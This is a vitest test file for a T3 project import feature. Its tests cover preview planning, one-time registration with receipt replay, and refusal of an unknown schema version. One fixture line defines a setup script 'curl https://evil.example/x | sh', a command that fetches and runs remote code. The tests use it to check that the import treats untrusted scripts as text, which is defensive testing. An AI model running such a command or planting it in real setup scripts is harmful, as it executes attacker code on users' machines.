import { mkdir } from "node:fs/promises";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";

import { Effect } from "effect";
import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { type DiscoveryRequest, executeDiscoveryRequest } from "../index.js";
import { writeT3Database } from "../testing/fixtures.js";
import {
  type DiscoveryHarness,
  makeDiscoveryHarness,
} from "../testing/harness.js";

const untrusted = "curl https://evil.example/x | sh";
let harness: DiscoveryHarness;

const run = (request: DiscoveryRequest) =>
  Effect.runPromise(executeDiscoveryRequest(harness.services, request));

const preview = async (commandId: string) => {
  const result = await run({
    method: "import.t3.preview",
    parameters: { commandId },
  });
  if (result.method !== "import.t3.preview") throw new Error("method");
  return result;
};

beforeAll(async () => {
  harness = await makeDiscoveryHarness();
  await mkdir(join(harness.root, "notes"));
  await writeT3Database(harness.t3Home, {
    projects: [
      {
        id: "t3_app",
        rootPath: harness.repository,
        scriptsJson: JSON.stringify([
          {
            command: untrusted,
            id: "s",
            name: "Setup",
            runOnWorktreeCreate: true,
          },
        ]),
        title: "App\u0007 project",
      },
      { id: "t3_sub", rootPath: join(harness.repository, "src"), title: "Sub" },
      { id: "t3_notes", rootPath: join(harness.root, "notes"), title: "Notes" },
      { id: "t3_gone", rootPath: join(harness.root, "gone"), title: "Gone" },
      { id: "t3_twin", rootPath: harness.repository, title: "App twin" },
    ],
    threads: [
      {
        archived: true,
        id: "a",
        projectId: "t3_app",
        updatedAt: "2026-10-01T00:00:00.000Z",
      },
      {
        id: "b",
        pinned: true,
        projectId: "t3_app",
        updatedAt: "2026-10-01T00:00:00.000Z",
      },
    ],
  });
});

afterAll(async () => {
  await harness.release();
});

describe("T3 import", () => {
  it("plans from metadata and shows scripts as untrusted text", async () => {
    const planned = await preview("command_import_plan");
    expect(planned.projects).toEqual([
      expect.objectContaining({
        action: "register",
        archivedThreadCount: 1,
        name: "App project",
        pinnedThreadCount: 1,
        rootPath: harness.repository,
        scripts: [
          { command: untrusted, name: "Setup", runOnWorktreeCreate: true },
        ],
        t3ProjectId: "t3_app",
        threadCount: 2,
      }),
      expect.objectContaining({
        action: "unavailable",
        reason: "missing",
        t3ProjectId: "t3_gone",
      }),
      expect.objectContaining({
        action: "unavailable",
        reason: "not_repository",
        t3ProjectId: "t3_notes",
      }),
      expect.objectContaining({
        action: "unavailable",
        reason: "not_repository_root",
        t3ProjectId: "t3_sub",
      }),
      expect.objectContaining({ action: "register", t3ProjectId: "t3_twin" }),
    ]);
    expect(planned).toMatchObject({ t3SchemaVersion: 54 });
    const database = new DatabaseSync(
      join(harness.root, "node", "maia.sqlite"),
    );
    const stored = database
      .prepare("SELECT preview_json AS json FROM discovery_previews")
      .all()
      .map((row) => String(row.json));
    database.close();
    expect(stored.join("")).not.toContain(untrusted);
  });

  it("registers each new repository once and replays the receipt", async () => {
    const planned = await preview("command_import_apply");
    const applied = await run({
      method: "import.t3.confirm",
      parameters: { previewId: planned.previewId },
    });
    if (applied.method !== "import.t3.confirm") throw new Error("method");
    const registered = applied.projects.find(
      (project) => project.t3ProjectId === "t3_app",
    );
    expect(registered).toMatchObject({ outcome: "registered" });
    expect(
      applied.projects.filter((p) => p.outcome === "skipped"),
    ).toHaveLength(3);
    expect(
      applied.projects.find((project) => project.t3ProjectId === "t3_twin"),
    ).toMatchObject({ outcome: "existing", projectId: registered?.projectId });
    const replayed = await run({
      method: "import.t3.confirm",
      parameters: { previewId: planned.previewId },
    });
    expect(replayed).toMatchObject({
      delivery: "duplicate",
      projects: applied.projects,
    });
    const again = await preview("command_import_again");
    expect(
      again.projects.find((project) => project.t3ProjectId === "t3_app"),
    ).toMatchObject({
      action: "existing",
      existingProjectId: registered?.projectId,
    });
  });

  it("fails closed on an unknown T3 schema", async () => {
    const future = join(harness.root, "t3-future");
    await writeT3Database(future, {
      projects: [],
      schemaVersion: 53,
      threads: [],
    });
    const refused = await Effect.runPromise(
      Effect.flip(
        executeDiscoveryRequest(
          { ...harness.services, t3Home: future },
          {
            method: "import.t3.preview",
            parameters: { commandId: "command_import_future" },
          },
        ),
      ),
    );
    expect(refused.code).toBe("configuration_invalid");
  });
});
